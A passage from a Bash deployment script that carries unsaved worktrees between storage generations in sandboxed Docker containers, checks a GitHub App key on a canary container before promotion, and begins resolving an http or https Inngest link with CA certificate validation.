  all=$(find "$r" -mindepth 3 -maxdepth 3 -type d -path "$r/*/worktrees/*" -name "$uuid" 2>/dev/null) || unmarked=1
  for x in $all; do
    x=${x#"$r"/}; b=${x%%/*}
    case "$b" in "$CARRY_NEW"|canary-*) continue ;; first-boot|prod-*) ;; *) continue ;; esac
    if ! has "$dealt" "$b/${x##*/}"; then unmarked=1; fi
  done
  if [ "$unmarked" = 0 ] && [ "$nomark" = 0 ]; then echo CARRY_MARKED; fi
# The counts of `report` are read before the go for `true`: none is better than one without the copies that could not be read.
elif [ "$unmarked" = 1 ] || [ "$nomark" = 1 ]; then
  exit 5
fi

over=0
for x in $moves; do
  b=${x%/*}; n=${x#*/}; src=$r/$b/worktrees/$n; m=$r/$b/worktrees/.soleur-markers/$n; dst=$nr/$n; nm=$nr/.soleur-markers/$n
  if [ -e "$dst" ] || [ -L "$dst" ]; then conflict=$((conflict + 1)); continue; fi
  if [ "$CARRY_MODE" = report ]; then moved=$((moved + 1)); continue; fi
  # Out of time: nothing is started for the rest, so that the counts still come.
  if [ "$over" = 0 ] && late; then over=1; fi
  if [ "$over" = 1 ]; then failed=$((failed + 1)); continue; fi
  # The date of the first carry, over all generations. It is there before the copy is.
  first=$({ echo "$CARRY_NOW"; for e in "$r"/*/worktrees/.soleur-markers/"$n"/carried-*; do t=${e##*/carried-}; case "$t" in $utc) echo "$t" ;; esac; done; } | sort | head -n 1)
  ok=0
  if [ ! -L "$nr" ] && [ -d "$nr" ] && [ "$(stat -c %d -- "$src")" = "$(stat -c %d -- "$nr")" ] \
    && folder "$nr/.soleur-markers" && folder "$nm" && file "$nm/carried-$first"; then
    if [ ! -L "$m/last-session" ] && [ -f "$m/last-session" ] && file "$nm/last-session"; then touch -r "$m/last-session" -- "$nm/last-session" || true; fi
    i=$(stat -c %i -- "$src")
    # The exit code of mv -n is 0 when the name is taken, so only the inode tells.
    mv -nT --no-copy -- "$src" "$dst" 2>/dev/null || true
    if [ ! -e "$src" ] && [ ! -L "$src" ] && [ "$(stat -c %i -- "$dst" 2>/dev/null)" = "$i" ]; then ok=1; fi
  fi
  if [ "$ok" = 1 ]; then
    moved=$((moved + 1))
    rm -f -- "$m"/carry-pending-* || true
    if ! has "$stays" "$n"; then rm -f -- "$nm/carry-stranded" || true; fi
  else
    failed=$((failed + 1))
    # Not when only the look after the rename failed: the copy that moved needs its date.
    if [ -e "$src" ] || [ -L "$src" ]; then rm -f -- "$nm"/carried-* "$nm/last-session" 2>/dev/null || true; fi
  fi
done
echo "CARRY_COUNTS saved=$saved moved=$moved failed=$failed conflict=$conflict kept=$kept gone=$gone disconnected=$disconnected backup_pending=$backup unproven=$unproven edits=$edits no_entry=$noentry unread=$unread"
'

# carry_setting <env file>: absent, false, true, report or invalid. A line that only resembles the setting is an attempt at it, and
# reads as invalid: a typo must not delete what the setting was to keep.
carry_setting() {
  local lines="" rc=0
  [[ -r "$1" ]] || { echo invalid; return 0; }
  lines="$(grep -aiE '^[[:space:]]*(export[[:space:]]+)?WORKTREE_CARRY_UNSAVED[[:space:]]*(=|$)' "$1")" || rc=$?
  case "$rc:$lines" in
    1:) echo absent ;;
    0:WORKTREE_CARRY_UNSAVED=false) echo false ;;
    0:WORKTREE_CARRY_UNSAVED=true) echo true ;;
    0:WORKTREE_CARRY_UNSAVED=report) echo report ;;
    *) echo invalid ;;
  esac
}

# carry_recorded: this host has run with `true`. Only "it is not there" is a no: a record that could not be looked up counts as one.
carry_recorded() {
  local err=""
  if err="$(LC_ALL=C stat -- "$CARRY_RECORD" 2>&1 >/dev/null)"; then return 0; fi
  [[ "$err" != *"No such file or directory"* ]]
}
carry_recorded_word() { if carry_recorded; then echo recorded=1; else echo recorded=0; fi; }

# carry_alert_later <reason> <level> <detail>: a Sentry post can take 10 s, and nobody is served while the copies move.
carry_alert_later() {
  logger -t "$LOG_TAG" "WORKTREES_CARRY_ALERT: reason=$1 level=$2 $3" || true
  CARRY_ALERTS+=("$1|$2|$3")
}
carry_alerts_flush() {
  local entry="" rest=""
  for entry in ${CARRY_ALERTS[@]+"${CARRY_ALERTS[@]}"}; do
    rest="${entry#*|}"
    worktrees_luks_emit "${entry%%|*}" "${rest%%|*}" "${rest#*|}"
  done
  CARRY_ALERTS=()
}

# carry_on_luks <path>: the reap's own mount test
carry_on_luks() {
  [[ "$("$FINDMNT_BIN" -no SOURCE --target "$1" 2>/dev/null | tail -n 1 | tr -d '[:space:]' || true)" == "$WORKTREES_LUKS_EXPECTED_SOURCE" ]]
}

# carry_clean: the verdict folder goes at the end of the step, at the next start of it, and in any later deploy. Without a folder it calls nothing.
# A killed check leaves files of another uid, so what this user cannot delete goes through a root container.
carry_clean() {
  rm -f ${CARRY_ENV_FILE:+"$CARRY_ENV_FILE"} ${CARRY_ERR_FILE:+"$CARRY_ERR_FILE"} || true
  CARRY_ENV_FILE="" CARRY_ERR_FILE=""
  if [[ ! -e "$CARRY_DIR" && ! -L "$CARRY_DIR" ]]; then return 0; fi
  timeout -k 2 10 docker rm -f soleur-worktree-carry-check soleur-worktree-carry-recheck soleur-worktree-carry >/dev/null 2>&1 || true
  rm -rf "${CARRY_DIR:?}" 2>/dev/null || true
  if [[ -e "$CARRY_DIR" && -n "${VERIFIED_REF:-}" ]] && carry_on_luks "$FLUSH_SCRATCH_ROOT"; then
    timeout -k 2 10 docker rm -f soleur-worktree-carry-clean >/dev/null 2>&1 || true
    timeout -k 2 20 docker run --rm --name soleur-worktree-carry-clean --network=none --log-driver none --cap-drop ALL --cap-add DAC_OVERRIDE --security-opt no-new-privileges -u 0 --entrypoint /bin/sh \
      --mount "type=bind,src=$FLUSH_SCRATCH_ROOT,dst=/flush" \
      "$VERIFIED_REF" -c 'rm -rf /flush/carry' >/dev/null 2>&1 200>&- || true
  fi
  if [[ -e "$CARRY_DIR" ]]; then worktrees_luks_emit carry_folder_left error "host=$HOST_KEY"; fi
  return 0
}

# carry_word <docker's exit code> <output>: the closed word that a look ended with
carry_word() {
  local word=""
  word="$(sed -n 's/^WORKTREE_CARRY_CHECK \([a-z_]*\)$/\1/p' <<<"$2")"
  case "$1:$word" in
    0:complete) echo complete ;;
    3:root_not_mounted | 3:root_proof_failed | 3:root_unreadable | 3:host_unverified | 3:store_disabled | 3:config_missing | 3:timed_out) echo "$word" ;;
    44:*) echo executor_absent ;;
    124:*) echo timed_out ;;
    137:*) echo killed ;;
    125:*) echo container_refused ;;
    *) echo "executor_failed_$1" ;;
  esac
}

# carry_check_generation <generation> <seconds>: writes this generation's verdicts, prints how it ended
carry_check_generation() {
  local gen="$1" secs="$2" hard="$(($2 + 20))" out="" rc=0
  timeout -k 2 10 docker rm -f soleur-worktree-carry-check >/dev/null 2>&1 || true
  # Single physical line -c script required for docker-run-tuple.py closed-world tokenization.
  out="$(
    timeout -k 5 "$hard" docker run --rm --name soleur-worktree-carry-check --log-driver none --memory 1536m --memory-swap 1536m \
      --cpu-shares 256 --pids-limit 256 --cap-drop ALL --security-opt no-new-privileges --ulimit core=0 --tmpfs /tmp:rw,nosuid,nodev,size=256m -u 1001 --entrypoint /bin/sh \
      --mount "type=bind,src=${WORKTREE_HOST_ROOT%/}/$gen/worktrees,dst=/var/lib/soleur/worktrees,readonly" \
      --mount "type=bind,src=$CARRY_DIR/scratch,dst=/scratch" \
      --mount "type=bind,src=$CARRY_DIR/verdicts,dst=/verdicts" \
      --env-file "$CARRY_ENV_FILE" \
      -e HOME=/tmp \
      -e "SOLEUR_HOST_KEY=$HOST_KEY" \
      -e "SOLEUR_HOST_PRIVATE_IP=$PROXY_BIND" \
      -e "SOLEUR_FLUSH_HOST=$HOST_KEY" \
      -e "SOLEUR_FLUSH_GENERATION=$gen" \
      -e SOLEUR_FLUSH_SCRATCH=/scratch \
      -e SOLEUR_CARRY_DIR=/verdicts \
      -e "SOLEUR_CARRY_SECONDS=$secs" \
      "$VERIFIED_REF" -c 'set -eu; [ -f /app/dist/server/worktree-flush.cjs ] || exit 44; rc=0; timeout -k 5 "$((SOLEUR_CARRY_SECONDS + 5))" node /app/dist/server/worktree-flush.cjs carry-check || rc=$?; find /scratch -mindepth 1 -delete || true; exit "$rc"' 200>&- 2>"$CARRY_ERR_FILE"
  )" || rc=$?
  if (( rc == 125 )); then
    logger -t "$LOG_TAG" "WORKTREES_CARRY_DOCKER_REFUSED: generation=$gen err=\"$(ENV_FILE="$CARRY_ENV_FILE" _cred_err_tail "$(tail -c 65536 "$CARRY_ERR_FILE" 2>/dev/null || true)")\"" || true
  fi
  carry_word "$rc" "$out"
}

# carry_recheck_generation <generation> <seconds>: the second look. File metadata only: no network, no database, no git.
carry_recheck_generation() {
  local gen="$1" secs="$2" hard="$(($2 + 3))" out="" rc=0
  # Single physical line -c script required for docker-run-tuple.py closed-world tokenization.
  out="$(
    timeout -k 2 "$hard" docker run --rm --name soleur-worktree-carry-recheck --network=none --log-driver none --memory 1536m --memory-swap 1536m \
      --pids-limit 256 --cap-drop ALL --security-opt no-new-privileges --ulimit core=0 --tmpfs /tmp:rw,nosuid,nodev,size=256m -u 1001 --entrypoint /bin/sh \
      --mount "type=bind,src=${WORKTREE_HOST_ROOT%/}/$gen/worktrees,dst=/var/lib/soleur/worktrees,readonly" \
      --mount "type=bind,src=$CARRY_DIR/verdicts,dst=/verdicts" \
      -e HOME=/tmp \
      -e "SOLEUR_FLUSH_GENERATION=$gen" \
      -e SOLEUR_CARRY_DIR=/verdicts \
      -e "SOLEUR_CARRY_SECONDS=$secs" \
      "$VERIFIED_REF" -c 'set -eu; [ -f /app/dist/server/worktree-flush.cjs ] || exit 44; exec timeout -k 1 "$SOLEUR_CARRY_SECONDS" node /app/dist/server/worktree-flush.cjs carry-recheck' 200>&- 2>/dev/null
  )" || rc=$?
  carry_word "$rc" "$out"
}

# carry_generations: the older production generations: the one that the old app uses, then the newest first. A canary serves no user, so its
# generation is only reaped. Fails when they could not be listed.
carry_generations() {
  local all="" gens="" gen="" first="" rest=""
  all="$(find "${WORKTREE_HOST_ROOT%/}" -mindepth 1 -maxdepth 1 -type d -printf '%f\n' 2>/dev/null)" || return 1
  while IFS= read -r gen; do
    if [[ "$gen" =~ ^(first-boot|prod-[0-9]{8}T[0-9]{6}Z-[0-9]+)$ && "$gen" != "$PROD_WORKTREE_GEN" ]]; then gens+="$gen"$'\n'; fi
  done <<<"$all"
  gens="$(LC_ALL=C sort -r <<<"$gens")" || return 1
  while IFS= read -r gen; do
    if [[ -z "$gen" ]]; then continue; fi
    if [[ "$gen" == "$CARRY_MOUNTED" ]]; then first="$gen"$'\n'; else rest+="$gen"$'\n'; fi
  done <<<"$gens"
  printf '%s%s' "$first" "$rest"
}

# carry_prepare: runs while the old app still serves, so it may take minutes. Always returns 0.
carry_prepare() {
  local start="$SECONDS" recorded=0 budget=0 deadline=0 gen="" gens="" word="" src="" unfinished=0 reasons="" listing_ok=1 folder_ok=1
  CARRY_SETTING="$(carry_setting "$ENV_FILE")"
  if carry_recorded; then recorded=1; fi
  case "$CARRY_SETTING" in
    true | report) CARRY_MODE="$CARRY_SETTING" ;;
    absent | false) CARRY_MODE=off ;;
    *)
      CARRY_MODE=keep
      worktrees_luks_emit carry_setting_invalid error "host=$HOST_KEY cause=value $(carry_recorded_word)"
      ;;
  esac
  if (( recorded == 1 )); then
    case "$CARRY_SETTING" in
      false) worktrees_luks_emit carry_setting_dropped error "host=$HOST_KEY setting=false copies=deleted_as_before" ;;
      absent | report)
        CARRY_MODE=keep
        worktrees_luks_emit carry_setting_dropped error "host=$HOST_KEY setting=$CARRY_SETTING copies=kept"
        ;;
    esac
  fi
  carry_clean
  if [[ "$CARRY_MODE" == off ]]; then return 0; fi
  # What a deploy that was killed left running. Here it costs no outage; a name that is still taken later ends that run with 125.
  timeout -k 2 10 docker rm -f soleur-worktree-carry soleur-worktree-carry-recheck soleur-worktree-carry-clean >/dev/null 2>&1 || true

  # Without the folder, the id or the mount there is no helper later, so nothing is marked and, except with `report`, the reap does not run.
  if ! validate_worktree_host_root || ! carry_on_luks "$(dirname "$FLUSH_SCRATCH_ROOT")" || [[ -L "$FLUSH_SCRATCH_ROOT" ]] \
    || ! mkdir -p "$FLUSH_SCRATCH_ROOT" || ! chmod 0700 "$FLUSH_SCRATCH_ROOT" || ! carry_on_luks "$FLUSH_SCRATCH_ROOT"; then
    folder_ok=0
  fi
  # Before everything else on the volume, which can fail. Without the record a later deploy could take a lost setting for one that was never on.
  if [[ "$CARRY_MODE" == true ]] && (( folder_ok == 1 )) && ! { [[ ! -L "$CARRY_RECORD" ]] && touch -- "$CARRY_RECORD"; } 2>/dev/null; then
    CARRY_MODE=keep
    worktrees_luks_emit carry_setting_invalid error "host=$HOST_KEY cause=record $(carry_recorded_word)"
  fi
  if (( folder_ok == 0 )) || ! mkdir -p "$CARRY_DIR/scratch" || ! mkdir "$CARRY_DIR/verdicts" || ! chmod 0700 "$CARRY_DIR" \
    || ! chmod 0777 "$CARRY_DIR/scratch" "$CARRY_DIR/verdicts" || ! carry_on_luks "$CARRY_DIR"; then
    worktrees_luks_emit carry_check_unfinished error "host=$HOST_KEY cause=no_folder"
    CARRY_CHECK=unfinished
    return 0
  fi
  CARRY_ID="$(od -An -N16 -tx1 /dev/urandom 2>/dev/null | tr -d ' \n' || true)"
  if [[ "$CARRY_MODE" == keep ]]; then return 0; fi

  src="$(docker inspect --format '{{range .Mounts}}{{if eq .Destination "/var/lib/soleur/worktrees"}}{{.Source}}{{end}}{{end}}' soleur-web-platform 2>/dev/null || true)"
  src="${src#"${WORKTREE_HOST_ROOT%/}/"}"
  src="${src%/worktrees}"
  if [[ "$src" =~ ^(first-boot|prod-[0-9]{8}T[0-9]{6}Z-[0-9]+)$ ]]; then CARRY_MOUNTED="$src"; fi

  budget=$((4800 - SECONDS - 240))
  if (( budget > CARRY_CHECK_MAX_SECS )); then budget="$CARRY_CHECK_MAX_SECS"; fi
  deadline=$((SECONDS + budget))
  if ! ls -A "$WORKTREE_HOST_ROOT" >/dev/null 2>&1; then listing_ok=0; fi
  if (( budget < 20 || listing_ok == 0 )) || ! CARRY_ENV_FILE="$(mktemp -t carry-env.XXXXXX)" || ! CARRY_ERR_FILE="$(mktemp -t carry-err.XXXXXX)"; then
    unfinished=1 reasons=not_started
  else
    grep -E "^(${FLUSH_ENV_NAMES})=" "$ENV_FILE" > "$CARRY_ENV_FILE" || true
    if ! gens="$(carry_generations)"; then unfinished=1 reasons=not_listed; fi
    while IFS= read -r gen; do
      [[ -n "$gen" ]] || continue
      if (( deadline - SECONDS <= 0 )); then word=timed_out; else word="$(carry_check_generation "$gen" "$((deadline - SECONDS))" </dev/null)"; fi
      if [[ "$word" != complete ]]; then
        unfinished=$((unfinished + 1))
        reasons+="${reasons:+,}$gen:$word"
      fi
    done <<<"$gens"
  fi
  # Nothing reads them after this, and the first one holds keys.
  rm -f ${CARRY_ENV_FILE:+"$CARRY_ENV_FILE"} ${CARRY_ERR_FILE:+"$CARRY_ERR_FILE"} || true
  CARRY_ENV_FILE="" CARRY_ERR_FILE=""
  CARRY_CHECK=finished
  if (( unfinished > 0 )); then
    CARRY_CHECK=unfinished
    worktrees_luks_emit carry_check_unfinished error "host=$HOST_KEY count=$unfinished generations=$reasons"
  fi
  CARRY_PRECHECK_S=$((SECONDS - start))
  return 0
}

# carry_over: runs while no app does. Always returns 0; CARRY_REAP says whether the reap may run.
carry_over() {
  local start="$SECONDS" deadline=$((SECONDS + CARRY_RECHECK_SECS)) gen="" gens="" out="" rc=0 ro="" counts_re="" word="" reasons=""
  if [[ "$CARRY_MODE" == off ]]; then return 0; fi
  if [[ "$CARRY_MODE" != report ]]; then CARRY_REAP=0; fi
  if [[ ! "$CARRY_ID" =~ ^[0-9a-f]{32}$ ]] || ! carry_on_luks "$WORKTREE_HOST_ROOT"; then return 0; fi
  if [[ "$CARRY_MODE" != keep ]]; then
    if ! gens="$(carry_generations)"; then reasons=not_listed; fi
    while IFS= read -r gen; do
      if [[ -z "$gen" ]] || { [[ "$CARRY_MOUNTED" != all && "$CARRY_MOUNTED" != "$gen" ]]; }; then continue; fi
      # Without a result of the first check there is nothing to confirm.
      if [[ ! -f "$CARRY_DIR/verdicts/$gen" ]]; then continue; fi
      # A look that does not finish names fewer copies, and what it does not name is kept.
      if (( deadline - SECONDS <= 0 )); then word=timed_out; else word="$(carry_recheck_generation "$gen" "$((deadline - SECONDS))" </dev/null)"; fi
      if [[ "$word" != complete ]]; then reasons+="${reasons:+,}$gen:$word"; fi
    done <<<"$gens"
    if [[ -n "$reasons" ]]; then
      CARRY_CHECK=unfinished
      carry_alert_later carry_check_unfinished error "host=$HOST_KEY look=second generations=$reasons"
    fi
  fi
  if [[ "$CARRY_MODE" == report ]]; then ro=",readonly"; fi
  if [[ "$CARRY_MODE" == true ]]; then CARRY_BEGAN=1; fi
  # One mount for the whole root: between two mounts a move would copy.
  # Single physical line -c script required for docker-run-tuple.py closed-world tokenization.
  out="$(
    timeout -k 2 "$CARRY_MOVE_HARD_SECS" docker run --rm --name soleur-worktree-carry --network=none --log-driver none --cap-drop ALL --cap-add CHOWN --cap-add DAC_OVERRIDE --cap-add FOWNER --security-opt no-new-privileges -u 0 --entrypoint /bin/sh \
      --mount "type=bind,src=$WORKTREE_HOST_ROOT,dst=/worktrees-root$ro" \
      --mount "type=bind,src=$CARRY_DIR/verdicts,dst=/verdicts,readonly" \
      -e "CARRY_MODE=$CARRY_MODE" \
      -e "CARRY_ID=$CARRY_ID" \
      -e "CARRY_NEW=$PROD_WORKTREE_GEN" \
      -e "CARRY_MOUNTED=$CARRY_MOUNTED" \
      -e "CARRY_NOW=$(date -u +%Y%m%dT%H%M%SZ)" \
      -e "CARRY_SECONDS=$CARRY_MOVE_SECS" \
      -e "CARRY_STOP_SECONDS=$CARRY_MOVE_STOP_SECS" \
      -e "CARRY_HELPER=$CARRY_HELPER_SH" \
      "$VERIFIED_REF" -c 'rc=0; printf "%s\n" "$CARRY_HELPER" | timeout -k 1 "$CARRY_STOP_SECONDS" /bin/sh -s || rc=$?; echo CARRY_ENDED; exit "$rc"' 200>&- 2>/dev/null
  )" || rc=$?
  if ! grep -qx CARRY_ENDED <<<"$out"; then timeout -k 2 5 docker rm -f soleur-worktree-carry >/dev/null 2>&1 || true; fi
  # Nothing but the known lines is read, and only counts can come through. Without CARRY_ENDED the helper may still run, next to the reap.
  if [[ "$CARRY_MODE" != report ]] && grep -qx CARRY_MARKED <<<"$out" && grep -qx CARRY_ENDED <<<"$out"; then CARRY_REAP=1; fi
  counts_re='^CARRY_COUNTS saved=[0-9]+ moved=[0-9]+ failed=[0-9]+ conflict=[0-9]+ kept=[0-9]+ gone=[0-9]+ disconnected=[0-9]+ backup_pending=[0-9]+ unproven=[0-9]+ edits=[0-9]+ no_entry=[0-9]+ unread=[0-9]+$'
  CARRY_COUNTS="$(grep -E "$counts_re" <<<"$out" | tail -n 1 || true)"
  CARRY_COUNTS="${CARRY_COUNTS#CARRY_COUNTS }"
  if [[ -z "$CARRY_COUNTS" ]]; then
    carry_alert_later carry_move_failed error "host=$HOST_KEY generation=$PROD_WORKTREE_GEN mode=$CARRY_MODE cause=unfinished rc=$rc"
  elif [[ "$CARRY_MODE" == true && ! "$CARRY_COUNTS" =~ \ failed=0\ conflict=0\ kept=0\  ]]; then
    carry_alert_later carry_move_failed error "host=$HOST_KEY generation=$PROD_WORKTREE_GEN $(grep -oE 'failed=[0-9]+ conflict=[0-9]+ kept=[0-9]+' <<<"$CARRY_COUNTS")"
  fi
  CARRY_OUTAGE_S=$((SECONDS - start))
  return 0
}

# carry_report: once the new app has started or failed to.
carry_report() {
  if [[ "$CARRY_MODE" == off ]]; then return 0; fi
  if (( CARRY_REAP == 0 )); then carry_alert_later carry_reap_skipped error "host=$HOST_KEY generation=$PROD_WORKTREE_GEN"; fi
  local mounted="$CARRY_MOUNTED"
  if [[ "$mounted" == all ]]; then mounted=unknown; fi
  logger -t "$LOG_TAG" "WORKTREES_CARRY: mode=$CARRY_MODE host=$HOST_KEY check=$CARRY_CHECK mounted=$mounted $(carry_recorded_word) ${CARRY_COUNTS:-counts=unknown} precheck_s=$CARRY_PRECHECK_S outage_s=$CARRY_OUTAGE_S" || true
  carry_alerts_flush
  return 0
}

# carry_kept_alert: the app did not start. A generation that copies may have moved into can hold the only copy of unsaved work, so it stays, and
# the next deploy carries it on. Returns 1 when nothing has moved.
carry_kept_alert() {
  if (( CARRY_BEGAN == 0 )); then return 1; fi
  worktrees_luks_emit carry_generation_kept error "host=$HOST_KEY generation=$PROD_WORKTREE_GEN" || true
}

# carry_reap: the reap of the older generations. In `report` and off it honours no mark. A finished reap under `false` ends what `true` had begun.
carry_reap() {
  if (( CARRY_REAP == 0 )); then return 0; fi
  if [[ "$CARRY_MODE" == off || "$CARRY_MODE" == report ]]; then CARRY_ID=""; fi
  reap_worktrees_generations except "$PROD_WORKTREE_GEN" || return 0
  if [[ "$CARRY_SETTING" == false ]]; then rm -f "$CARRY_RECORD" || true; fi
  return 0
}

# record_github_app_key_verified_ref <digest-ref>: (#8609 c) persist the digest verify_image_signature
# just verified under the main-pinned identity, for the fresh-boot overlay's equality check (see
# GITHUB_APP_KEY_VERIFIED_REF_FILE). Atomic (mktemp 0600 beside the target, then mv). Best-effort:
# a failed write only means a later fresh boot of this host gets no key (loud there), so it never
# fails the deploy.
record_github_app_key_verified_ref() {
  local tmp=""
  if tmp="$(mktemp "${GITHUB_APP_KEY_VERIFIED_REF_FILE}.XXXXXX" 2>/dev/null)" \
    && chmod 600 "$tmp" && printf '%s\n' "$1" > "$tmp" && mv -f "$tmp" "$GITHUB_APP_KEY_VERIFIED_REF_FILE"; then
    return 0
  fi
  if [[ -n "$tmp" ]]; then rm -f "$tmp" 2>/dev/null || true; fi
  github_app_key_emit verified_ref_unrecorded info
  return 0
}

# github_app_key_canary_check: the key check before the swap (#8609 plan §3.3), run against the
# CANARY container. Presence first (no network), then acceptance: the baked probe signs an App JWT
# from the canary's own env and calls GET /app. Returns 1 with CANARY_FAIL_REASON set to refuse
# promotion — the existing rollback arm then keeps the running container serving. `transport`
# (GitHub unreachable or rate-limited) promotes with a warning; a hotfix must not wait on GitHub.
# `absent` (an image without the probe) promotes too, but at warning: after this PR bakes the probe,
# a NEW image without it is a build regression that silently disables the acceptance half.
#
# The probe runs under `env -i` with absolute paths (#8609 d-2): only GITHUB_APP_ID and
# GITHUB_APP_PRIVATE_KEY reach node, so no prd-set PATH / NODE_* / LD_* / proxy / CA variable can
# pick the interpreter or hook the TLS stack. The values are expanded INSIDE the container from its
# own env (the single-quoted script), never passed on this host's docker argv.
github_app_key_canary_check() {
  local out rc=0 ctx="source=${GITHUB_APP_KEY_SOURCE:-} fetch=${GITHUB_APP_KEY_FETCH:-}"
  GITHUB_APP_KEY_PROBE_REASON=""
  if ! github_app_key_present "$ENV_FILE"; then
    GITHUB_APP_KEY_PROBE=missing
    github_app_key_emit key_missing error "$ctx"
    CANARY_FAIL_REASON="canary_github_app_key_missing"
    return 1
  fi
  # `[ -f … ] || exit 127`: `node <absent file>` exits 1, the rejected class, and an image older
  # than the probe must read as absent (127) instead. stderr is discarded, never forwarded.
  out="$(docker exec soleur-web-platform-canary /bin/sh -c '[ -f "$1" ] || exit 127; exec /usr/bin/env -i PATH=/usr/local/bin:/usr/bin:/bin GITHUB_APP_ID="$GITHUB_APP_ID" GITHUB_APP_PRIVATE_KEY="$GITHUB_APP_PRIVATE_KEY" /usr/local/bin/node "$1"' \
    github-app-key-probe "$GITHUB_APP_KEY_PROBE_MJS" 2>/dev/null)" || rc=$?
  # Anchored over the WHOLE output: exactly one line from the enum (a `rejected` line may carry
  # the probe's closed reason), or no verdict at all.
  if [[ "$out" =~ ^github_app_key_probe=(ok|transport)$ ]]; then
    GITHUB_APP_KEY_PROBE="${BASH_REMATCH[1]}"
  elif [[ "$out" =~ ^github_app_key_probe=rejected(\ reason=(no_app_id|unparseable_key|http_401|http_404|wrong_app|http_other))?$ ]]; then
    GITHUB_APP_KEY_PROBE=rejected
    GITHUB_APP_KEY_PROBE_REASON="${BASH_REMATCH[2]:-unspecified}"
  elif (( rc == 127 )); then
    GITHUB_APP_KEY_PROBE=absent
  else
    GITHUB_APP_KEY_PROBE=rejected
    GITHUB_APP_KEY_PROBE_REASON=no_verdict
  fi
  case "$GITHUB_APP_KEY_PROBE" in
    ok)        github_app_key_emit probe_ok info "$ctx rc=$rc"; return 0 ;;
    transport) github_app_key_emit probe_transport warning "$ctx rc=$rc"; return 0 ;;
    absent)    github_app_key_emit probe_absent warning "$ctx rc=$rc"; return 0 ;;
  esac
  github_app_key_emit probe_rejected error "$ctx rc=$rc reason=$GITHUB_APP_KEY_PROBE_REASON"
  CANARY_FAIL_REASON="canary_github_app_key_rejected"
  return 1
}

# >>> inngest-link-resolver >>>
# resolve_inngest_link <env-snapshot> (#10136, ADR-294): the SINGLE chokepoint that decides which Inngest link the
# web container is handed, and the only writer of the CA file that becomes a trust anchor for EVERY Node outbound
# TLS connection in that container (NODE_EXTRA_CA_CERTS). Everything downstream (the canary and prod `docker run`,
# the probes through $INNGEST_LINK_DIR/inngest-link.env, docker-run-tuple.py) accepts exactly the pair it can produce:
#   http://10.0.1.40:8288   only on a CLEAN not-found of the flag, or a lapsed `pending:` lease;
#   https://10.0.1.40:8443  otherwise, or the deploy FAILS (non-zero, the old container keeps serving). Never a downgrade.
# The flag is INNGEST_LINK_TLS in the soleur/prd snapshot resolve_env_file already wrote (a missing key is
# authoritative absence; stderr is never parsed): allowlist ^(1|pending:[0-9]{1,10})$, a `pending:<epoch>` is honoured
# only while epoch <= now+31 min AND now < epoch+30 min, any other non-empty value fails the deploy. The two Doppler
# metadata lines of the snapshot (`doppler secrets download` always injects DOPPLER_PROJECT/DOPPLER_CONFIG, see
# .github/actions/infra-credentials/action.yml) must name soleur/prd when PRESENT (a mis-bound token must never read
# "absent"); a snapshot that lacks them cannot be judged wrong, so with the flag ABSENT it resolves http with a
# `scope_unverified` warning UNLESS this host last ran https (last-scheme, below): a legitimate `off` always has a verified scope
# (Doppler injects the lines), so an unverifiable snapshot on a host that was https is a wrong-token or partial download and
# fails closed (scope_mismatch field=unverified previous=https). With the flag set it always fails closed. A run whose scope
# was unverified never records a scheme (it must not erase the evidence).
# TRUST-ANCHOR ORDERING (security F1/F2): the CA (INNGEST_TLS_CA, base64) is touched ONLY when https is resolved. With the
# flag absent (or a lapsed lease) nothing is read from Doppler or validated: the docker bind source is only ensured to exist as an
# EMPTY placeholder FILE (created if missing; an empty directory docker made there is removed; a NON-empty regular file left by
# an earlier https deploy is replaced by an empty one only AFTER the new container started - staged here, done atomically (new inode)
# by inngest_link_commit_scheme, because the old https container stays live through the canary and the cron drain and a restart of
# it re-mounts the path), so a bad
# or substituted secret can neither fail a flag-off deploy nor become a trust anchor in a non-strict state. With https resolved the CA is
# read (from the snapshot, else Doppler with retries), VALIDATED, proven by the host-side `curl --cacert <CANDIDATE>` self-gate
# against the real listener, and only THEN installed (mktemp + rename under $INNGEST_LINK_DIR, /mnt/data/inngest-link, deploy-owned,
# created here with mkdir -p; the docker bind source is the FILE, so it must exist before `docker run`). A gate failure leaves
# the previously installed file untouched. The validator is a deny-list: <= 4 KiB, no PRIVATE KEY, EXACTLY ONE CERTIFICATE
# block, parses, not expired, not CA:TRUE, keyUsage without Certificate Sign (a no-basicConstraints keyCertSign certificate is a
# working issuing CA). Any of {CA read error, CA empty/invalid, self-gate failure, install failure} fails the strict deploy. The
# self-gate proves only the host OUTPUT path and the pinned bytes, not container egress or Node trust (the canary does); a
# substituted CA fails against the real host, so it denies service rather than enabling a MITM.
# DOWNGRADE MEMORY (security F4): $INNGEST_LINK_DIR/last-scheme (https|http, atomic, validated on read) remembers the scheme
# the last deploy actually STARTED (recorded by inngest_link_commit_scheme after the production container started, never at
# resolve time, so a failed flip canary plus its revert leaves it alone). A host that last ran https and now resolves http with a
# VERIFIED scope emits a warning event `https_to_http` (Sentry level warning; no alert rule routes it yet, tracked in #10556,
# so it is journald/Sentry-issue evidence only) and proceeds; with an UNVERIFIED scope it fails closed (above).
# $INNGEST_LINK_DIR/inngest-link.env is written from enum branches and constants ONLY, never from flag or CA text; the
# probes parse it with a key allowlist and never source it. Sets: INNGEST_BASE_URL_RESOLVED, INNGEST_LINK_STATE
# (http_default|http_lease_expired|https_flag|https_pending), INNGEST_LINK_REASON (a fixed token on failure; inngest_link_scrub_env_file also sets it),
# INNGEST_LINK_CA_STRICT, INNGEST_LINK_SELFGATE_PHASE (reset to empty on every call; one of the seven stage tokens only when the https
# self-gate failed, which write_state records as the deploy-state key inngest_link_selfgate_phase). Returns 0, or 1 with INNGEST_LINK_REASON set. The caller invokes it with
# `|| rc=$?` (set -e is OFF inside), so every step below handles its own failure.
INNGEST_LINK_HTTP_URL="http://10.0.1.40:8288"
INNGEST_LINK_HTTPS_URL="https://10.0.1.40:8443"
INNGEST_LINK_DIR="${INNGEST_LINK_DIR:-/mnt/data/inngest-link}"
INNGEST_BASE_URL_RESOLVED=""
INNGEST_LINK_STATE=""
INNGEST_LINK_REASON=""
INNGEST_LINK_CA_STRICT=0
INNGEST_LINK_PENDING_SCHEME=""
INNGEST_LINK_PENDING_CA_RESET=0

inngest_link_event() { # <class> <level> [detail]: journald always, Sentry for warning/error (best effort)
  local cls="$1" level="$2" detail="${3:-}" payload
  logger -t "$LOG_TAG" "INNGEST_LINK: class=$cls level=$level${detail:+ $detail}" || true
  [[ "$level" == info ]] && return 0
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
